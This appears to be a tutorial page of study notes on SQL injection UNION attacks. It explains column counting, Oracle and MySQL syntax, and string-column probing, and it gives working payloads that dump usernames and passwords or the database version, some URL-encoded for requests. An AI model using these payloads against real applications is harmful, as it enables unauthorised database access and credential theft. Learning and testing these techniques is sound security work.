# SQL Injection - UNION Attacks

## Quick Links

**Jump to a section on this page:**

- [1. DETERMINING THE NUMBER OF COLUMNS REQUIRED](#1-determining-the-number-of-columns-required)
- [2. DATABASE SPECIFIC SYNTAX](#2-database-specific-syntax)
- [3. FINDING COLUMNS WITH A USEFUL DATA TYPE](#3-finding-columns-with-a-useful-data-type)
- [4. Retrieving multiple values within a single column](#4-retrieving-multiple-values-within-a-single-column)
- [5. PRACTICAL EXAMPLE WITH STRING CONCATENATION](#5-practical-example-with-string-concatenation)

**Related:** [SQL Injection](../README.md)

---

In cases where the application responds with the results of a SQL query, an attacker can use a SQL injection vulnerability to retrieve data from other tables within the database. 

> You can use the `UNION` keyword to execute an additional `SELECT` query and append the results to the original query.

```sql
SELECT a, b FROM table1 UNION SELECT c, d FROM table2
```
This SQL query returns a single result set with two columns, containing values from columns `a` and `b` in `table1` and columns `c` and `d` in `table2`.

For a `UNION` query to work, **two key requirements** must be met:

- The individual queries must return the *same number of columns*.
- The *data types* in each column must be compatible between the individual queries.

---
## 1. DETERMINING THE NUMBER OF COLUMNS REQUIRED

**Goal:** Determine how many columns the original SQL query returns before using a `UNION SELECT` attack.
    
**Method 1 - `ORDER BY`:**
    
*Increment the column index* until the application/database returns an error.

Example:        
```sql
' ORDER BY 1-- '
' ORDER BY 2-- '
' ORDER BY 3-- '
```
        
If `ORDER BY 3` causes an error, the query likely returns **2 columns**.
You only need to detect a difference in the response; the actual DB error may be hidden.
        
**Method 2 - `UNION SELECT NULL`:**
    
Increment the number of `NULL` values:
```sql
' UNION SELECT NULL-- '
' UNION SELECT NULL,NULL-- '
' UNION SELECT NULL,NULL,NULL-- '
```
        
The correct number of `NULL`s = **number of columns** in the original query.
        
If the count is wrong, the `UNION` fails because both queries must return the same number of columns.
        
`NULL` is used because it is generally compatible with different column data types.
        
> **Important:** The `UNION SELECT NULL` method may be unreliable if the application hides errors or handles `NULL` results in a way that makes successful and failed requests look identical.

---
## 2. DATABASE SPECIFIC SYNTAX

**Oracle**: Requires a `FROM` keyword and specify a *valid table*.
```sql
' UNION SELECT NULL FROM DUAL--
```
The payloads described use the double-dash comment sequence `--` to comment out the remainder of the original query following the injection point. 

On MySQL, the double-dash sequence must be followed by a space. Alternatively, the hash character `#` can be used to identify a comment.

---
## 3. FINDING COLUMNS WITH A USEFUL DATA TYPE

After you determine the number of required columns, you can probe each column to test **whether it can hold string data.** 

You can submit a series of `UNION SELECT` payloads that place a string value into each column in turn. 
For example, if the query returns four columns, you would submit:

```sql
' UNION SELECT 'a',NULL,NULL,NULL-- 
' UNION SELECT NULL,'a',NULL,NULL-- 
' UNION SELECT NULL,NULL,'a',NULL-- 
' UNION SELECT NULL,NULL,NULL,'a'--
```
If the column data type is not compatible with string data, the injected query will cause a database error, such as:
```
Conversion failed when converting the varchar value 'a' to data type int.
```
---
## 4. Retrieving multiple values within a single column

In some cases the query in the previous example may only return a single column.

You can retrieve multiple values together within this single column by *concatenating the values together*. You can include a **separator** to let you distinguish the combined values. 
For example, on Oracle you could submit the input:

```sql
' UNION SELECT username || '~' || password FROM users--
```
```sql
'+UNION+SELECT+NULL,username||'~'||password+FROM+users--
```
---
## 5. PRACTICAL EXAMPLE WITH STRING CONCATENATION

For example, if an application executes the following query containing the user input `Gifts`:

```sql
SELECT name, description FROM products WHERE category = 'Gifts'
```

An attacker can submit the input:

```sql
' UNION SELECT username, password FROM users--
```

This causes the application to return all usernames and passwords along with the names and descriptions of products.

String concatenation mistake:

```sql
Clothing%2c+shoes+and+accessories
```

Can be exploited to retrieve the database's version (Oracle):

```sql
Clothing%2c+shoes+and+accessories'+UNION+SELECT+BANNER,+NULL+FROM+v$version--
```
For MySQL and Microsoft:

```sql
Toys+%26+Games'+UNION+SELECT+@@version,+NULL#
```
